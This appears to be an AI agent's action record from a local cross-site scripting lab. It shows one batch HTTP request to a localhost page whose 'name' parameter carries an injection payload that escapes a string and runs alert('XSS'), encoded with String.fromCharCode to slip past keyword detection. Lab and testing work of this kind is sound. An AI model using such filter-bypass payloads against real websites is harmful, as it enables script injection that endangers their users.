# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 测试多种绕过关键字检测的payload观察Win/Failed状态变化","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32833","keyword":"circle","paths":"/page?name=%22%3B%20new%20Function(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))();//","timeout":10},"identifier":"batch_flag_payload_tests"}
```

